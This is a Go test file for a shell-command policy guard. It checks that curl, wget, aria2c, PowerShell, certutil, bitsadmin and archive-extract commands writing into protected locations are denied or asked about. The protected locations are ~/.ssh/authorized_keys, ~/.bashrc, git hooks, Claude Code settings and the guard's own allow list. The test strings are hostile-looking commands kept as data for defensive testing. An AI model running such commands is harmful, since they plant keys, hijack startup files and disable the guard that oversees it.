package policy

import (
	"strings"
	"testing"
	"time"
)

// downloadWriteRows are the write rows a download or extract target reaches
// (review P6): a pass case must not be stopped by one of them.
var downloadWriteRows = map[string]bool{
	"R-114": true, "R-152": true, "R-154": true, "R-155": true, "R-156": true,
	"R-160": true, "R-161": true, "R-165": true,
}

// p6Case is one download or extract line: rule and want (enforce) for a
// stop, or rule "" for a line no write row stops.
type p6Case struct {
	name, line, rule string
	want             Decision
}

// runP6Cases evaluates each case in enforce mode from cwd (in home or
// root's project when cwd is empty) with the given dialect.
func runP6Cases(t *testing.T, home, cwd string, dialect Dialect, cases []p6Case) {
	t.Helper()
	root := home + "/proj"
	if strings.Contains(home, `\`) {
		root = home + `\proj`
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			dir := cwd
			if dir == "" {
				dir = root
			}
			e, err := New(Config{Mode: ModeEnforce, Home: home, LaunchVerbs: testLaunchVerbs})
			if err != nil {
				t.Fatal(err)
			}
			v := e.Evaluate(Event{
				Kind: KindShellExec, Target: tc.line, Dialect: dialect,
				Cwd: dir, ProjectRoot: root, SessionID: "s1",
				Now: time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC),
			})
			stopped := downloadWriteRows[v.RuleID] && (v.Decision == DecisionDeny || v.Decision == DecisionAsk)
			switch {
			case tc.rule != "" && (v.RuleID != tc.rule || v.Decision != tc.want):
				t.Errorf("want %s %s, got %q %s (%q)", tc.rule, tc.want, v.RuleID, v.Decision, v.Reason)
			case tc.rule == "" && stopped:
				t.Errorf("want no write row, got %s %s (%q)", v.RuleID, v.Decision, v.Reason)
			}
		})
	}
}

// TestDownloadOutputIsAWrite pins review P6 (v1.49.2 lane GUARD round 4,
// the lead's ruling: fix in this release): a downloader's output file is a
// write, judged by the same write rows as `cp x TARGET`.
func TestDownloadOutputIsAWrite(t *testing.T) {
	t.Parallel()
	const url = `https://example.com/x`
	runP6Cases(t, "/home/u", "", DialectPosix, []p6Case{
		// The review's lines.
		{"curl -so Claude Code settings", `curl -so ~/.claude/settings.json file:///home/u/proj/x`, "R-160", DecisionDeny},
		{"curl -o observer config", `curl -o ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		{"curl -so guard allow list", `curl -so ~/.observer/guard-allow.json file:///home/u/proj/x`, "R-160", DecisionDeny},
		{"curl -so project Claude settings", `curl -so .claude/settings.json file:///home/u/proj/x`, "R-160", DecisionDeny},
		{"curl -so a git hook (as cp asks)", `curl -so .git/hooks/pre-commit file:///home/u/proj/x`, "R-156", DecisionAsk},
		{"curl -o authorized_keys is a write", `curl -o ~/.ssh/authorized_keys ` + url, "R-152", DecisionDeny},
		// curl's other spellings.
		{"curl --output", `curl --output ~/.bashrc ` + url, "R-154", DecisionDeny},
		{"curl --output=", `curl --output=` + "~/.claude/settings.json " + url, "R-160", DecisionDeny},
		{"curl --out (abbreviated)", `curl --out ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		{"curl -o in a later cluster", `curl -sSLo ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		{"curl -o under --output-dir", `curl --output-dir ~/.claude -o settings.json ` + url, "R-160", DecisionDeny},
		{"curl -O under --output-dir", `curl -O --output-dir ~/.claude https://example.com/settings.json`, "R-160", DecisionDeny},
		{"curl -O, any name, into --output-dir ~/.claude", `curl -O --output-dir ~/.claude https://example.com/a.bin`, "R-160", DecisionDeny},
		{"curl -O in a protected directory", `cd ~/.claude && curl -O https://example.com/settings.json`, "R-160", DecisionDeny},
		{"curl -O, query dropped", `cd ~/.claude && curl -O 'https://example.com/settings.json?v=1'`, "R-160", DecisionDeny},
		{"curl --remote-name-all", `cd ~/.observer && curl --remote-name-all https://example.com/config.toml`, "R-160", DecisionDeny},
		{"curl -OJ: the server names it", `cd ~/.claude && curl -OJ ` + url, "R-160", DecisionDeny},
		{"curl -O with a glob", `cd ~/.claude && curl -O 'https://example.com/{a,settings.json}'`, "R-160", DecisionDeny},
		{"curl -O from a variable", `cd ~/.claude && curl -O "$U"`, "R-160", DecisionDeny},
		{"curl -o a #1 template", `curl -o '~/.claude/#1' 'https://example.com/{settings.json}'`, "R-160", DecisionDeny},
		{"curl -o a #1 template climbing out", `curl -o 'proj-#1' 'https://example.com/{x/../../.claude/settings.json}'`, "R-160", DecisionDeny},
		{"curl -o a template it cannot expand", `curl -o '~/.claude/#1' "$U"`, "R-160", DecisionDeny},
		{"curl -D writes the headers", `curl -D ~/.bashrc ` + url, "R-154", DecisionDeny},
		{"curl -c writes the cookie jar", `curl -c ~/.observer/x ` + url, "R-160", DecisionDeny},
		{"curl --trace", `curl --trace ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		{"curl --stderr", `curl --stderr ~/.bashrc ` + url, "R-154", DecisionDeny},
		{"curl -o under sudo", `sudo curl -o ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		// wget.
		{"wget -O", `wget -O ~/.claude/settings.json ` + url, "R-160", DecisionDeny},
		{"wget -qO", `wget -qO ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		{"wget --output-document=", `wget --output-document=~/.claude/settings.json ` + url, "R-160", DecisionDeny},
		{"wget --output-doc (abbreviated)", `wget --output-doc ~/.claude/settings.json ` + url, "R-160", DecisionDeny},
		{"wget -P a protected directory", `wget -P ~/.claude https://example.com/settings.json`, "R-160", DecisionDeny},
		{"wget --directory-prefix=", `wget --directory-prefix=~/.observer https://example.com/a.bin`, "R-160", DecisionDeny},
		{"wget in a protected directory", `cd ~/.claude && wget https://example.com/settings.json`, "R-160", DecisionDeny},
		{"wget, a directory URL", `cd ~/.observer && wget https://example.com/`, "R-160", DecisionDeny},
		{"wget --content-disposition", `cd ~/.claude && wget --content-disposition ` + url, "R-160", DecisionDeny},
		{"wget -r into home", `cd ~ && wget -r https://example.com/`, "R-152", DecisionDeny},
		{"wget -e output_document", `wget -e output_document=~/.bashrc ` + url, "R-154", DecisionDeny},
		{"wget -e dir_prefix", `wget -e dir_prefix=~/.observer https://example.com/a.bin`, "R-160", DecisionDeny},
		{"wget -o writes its log", `wget -o ~/.bashrc ` + url, "R-154", DecisionDeny},
		{"wget --save-cookies", `wget --save-cookies ~/.observer/c ` + url, "R-160", DecisionDeny},
		{"wget2 -O", `wget2 -O ~/.observer/config.toml ` + url, "R-160", DecisionDeny},
		// aria2c.
		{"aria2c -d -o", `aria2c -d ~/.claude -o settings.json ` + url, "R-160", DecisionDeny},
		{"aria2c --dir= --out=", `aria2c --dir=~/.claude --out=settings.json ` + url, "R-160", DecisionDeny},
		{"aria2c into ~/.observer (the SDK key first)", `aria2c --dir=~/.observer --out=config.toml ` + url, "R-152", DecisionDeny},
		{"aria2c -d, the server names it", `aria2c -d ~/.claude ` + url, "R-160", DecisionDeny},
		{"aria2c -o in a protected directory", `cd ~/.claude && aria2c -o settings.json ` + url, "R-160", DecisionDeny},
		// HTTPie and xh.
		{"http -o", `http -o ~/.observer/config.toml GET ` + url, "R-160", DecisionDeny},
		{"xh --download --output", `xh --download --output ~/.bashrc ` + url, "R-154", DecisionDeny},
		{"http --download in a protected directory", `cd ~/.claude && http --download ` + url, "R-160", DecisionDeny},
		// Another write row: the project guard policy file.
		{"curl -o the project guard policy (R-161 flags)", `curl -o .observer/guard-policy.toml ` + url, "R-161", DecisionFlag},
		// Ordinary downloads pass.
		{"curl -o in the project", `curl -o out.json ` + url, "", 0},
		{"curl -o - to standard output", `curl -o - ` + url + ` | jq .`, "", 0},
		{"curl -O in the project", `curl -O https://example.com/settings.json`, "", 0},
		{"curl -O into a build directory", `curl -O --output-dir build https://example.com/a.tgz`, "", 0},
		{"curl -OJ in the project", `curl -OJ ` + url, "", 0},
		{"curl -o a template in the project", `curl -o 'out-#1.json' 'https://example.com/{a,b}'`, "", 0},
		{"curl -D - to standard output", `curl -D - ` + url, "", 0},
		{"wget in the project", `wget https://example.com/a.tgz`, "", 0},
		{"wget -O - piped", `wget -qO- ` + url + ` | sh -c 'cat >/dev/null'`, "", 0},
		{"wget -P build", `wget -P build https://example.com/a.tgz`, "", 0},
		{"wget -r in the project", `wget -r -np https://example.com/docs/`, "", 0},
		{"aria2c -d downloads", `aria2c -d downloads ` + url, "", 0},
		{"http --download in the project", `http --download ` + url, "", 0},
	})
}

// TestArchiveExtractIsAWrite pins review P6's extractors: the members of
// an archive land under -C/-d/-o (else the current directory) with names
// the guard cannot read, so the directory is judged by what it holds
// (dirCovers).
func TestArchiveExtractIsAWrite(t *testing.T) {
	t.Parallel()
	runP6Cases(t, "/home/u", "", DialectPosix, []p6Case{
		{"tar -x -C Claude Code's directory", `tar -x -C ~/.claude -f x.tar`, "R-160", DecisionDeny},
		{"tar xzf -C", `tar xzf x.tgz -C ~/.observer`, "R-152", DecisionDeny},
		{"tar --directory=", `tar -xf x.tar --directory=~/.claude`, "R-160", DecisionDeny},
		{"tar into home", `tar -xf x.tar -C ~`, "R-152", DecisionDeny},
		{"tar into .git", `tar -xf x.tar -C .git`, "R-114", DecisionDeny},
		{"tar into .git/hooks", `tar -xf x.tar -C .git/hooks`, "R-156", DecisionAsk},
		{"tar in a protected directory", `cd ~/.claude && tar -xf /tmp/x.tar`, "R-160", DecisionDeny},
		{"tar in home", `cd ~ && tar xzf /tmp/x.tgz`, "R-152", DecisionDeny},
		{"unzip -d Claude Code's directory", `unzip x.zip -d ~/.claude`, "R-160", DecisionDeny},
		{"unzip in home", `cd ~ && unzip /tmp/x.zip`, "R-152", DecisionDeny},
		{"7z x -o", `7z x x.7z -o` + "~/.claude", "R-160", DecisionDeny},
		{"7z e in home", `cd ~ && 7z e /tmp/x.7z`, "R-152", DecisionDeny},
		// V1492-GUARD-26: an extract into the project root asks (R-156):
		// its members may write .git/hooks or .claude/settings.json.
		{"tar in the project", `tar -xzf x.tgz`, "R-156", DecisionAsk},
		{"git clone into the project root", `git clone https://example.com/r.git .`, "R-156", DecisionAsk},
		// Ordinary extracts pass.
		{"tar -C build", `tar -xzf x.tgz -C build`, "", 0},
		{"tar -t lists", `cd ~ && tar -tzf /tmp/x.tgz`, "", 0},
		{"tar -c creates", `cd ~ && tar -czf /tmp/x.tgz proj`, "", 0},
		{"unzip in the project", `unzip x.zip`, "R-156", DecisionAsk},
		{"unzip -d vendor", `unzip x.zip -d vendor`, "", 0},
		{"unzip -l lists", `cd ~ && unzip -l /tmp/x.zip`, "", 0},
		{"7z x in the project", `7z x x.7z`, "R-156", DecisionAsk},
		{"7z x into a subfolder", `7z x x.7z -ovendor`, "", 0},
		{"7z l lists", `cd ~ && 7z l /tmp/x.7z`, "", 0},
	})
}

// TestWindowsDownloadOutputIsAWrite pins review P6's Windows downloaders:
// Invoke-WebRequest / Invoke-RestMethod -OutFile (and PowerShell's bare
// curl and wget, read both ways), Start-BitsTransfer, certutil -urlcache,
// bitsadmin /transfer.
func TestWindowsDownloadOutputIsAWrite(t *testing.T) {
	t.Parallel()
	const home = `C:\Users\u`
	const url = `https://example.com/x`
	runP6Cases(t, home, "", DialectPowerShell, []p6Case{
		{"Invoke-WebRequest -OutFile", `Invoke-WebRequest -Uri ` + url + ` -OutFile C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"iwr -OutFile", `iwr ` + url + ` -OutFile C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"irm -o (a prefix)", `irm ` + url + ` -o C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"-OutFile:value", `Invoke-WebRequest ` + url + ` -OutFile:C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"-OutFile into the directory (PowerShell 7.4)", `iwr ` + url + ` -OutFile C:\Users\u\.observer`, "R-160", DecisionDeny},
		{"bare curl -o", `curl -o C:\Users\u\.observer\config.toml ` + url, "R-160", DecisionDeny},
		{"bare wget -O", `wget -O C:\Users\u\.observer\config.toml ` + url, "R-160", DecisionDeny},
		{"Start-BitsTransfer -Destination", `Start-BitsTransfer -Source ` + url + ` -Destination C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"Start-BitsTransfer by position", `Start-BitsTransfer ` + url + ` C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"Start-BitsTransfer into the directory", `Start-BitsTransfer ` + url + ` C:\Users\u\.observer`, "R-160", DecisionDeny},
		{"certutil -urlcache", `certutil -urlcache -split -f ` + url + ` C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"certutil /urlcache", `certutil.exe /urlcache /f ` + url + ` C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"certutil -decode", `certutil -decode x.b64 C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		{"bitsadmin /transfer", `bitsadmin /transfer j /download ` + url + ` C:\Users\u\.observer\config.toml`, "R-160", DecisionDeny},
		// Ordinary downloads pass.
		{"iwr -OutFile in the project", `iwr ` + url + ` -OutFile out.zip`, "", 0},
		{"Start-BitsTransfer in the project", `Start-BitsTransfer ` + url + ` out.zip`, "", 0},
		{"certutil -urlcache in the project", `certutil -urlcache -split -f ` + url + ` out.bin`, "", 0},
		{"certutil -hashfile", `certutil -hashfile C:\Users\u\.observer\config.toml SHA256`, "", 0},
	})
	runP6Cases(t, home, "", DialectCmd, []p6Case{
		{"cmd certutil -urlcache", `certutil -urlcache -f ` + url + ` %USERPROFILE%\.observer\config.toml`, "R-160", DecisionDeny},
		{"cmd curl.exe -o", `curl.exe -o C:\Users\u\.observer\config.toml ` + url, "R-160", DecisionDeny},
		{"cmd curl.exe -o in the project", `curl.exe -o out.json ` + url, "", 0},
	})
}
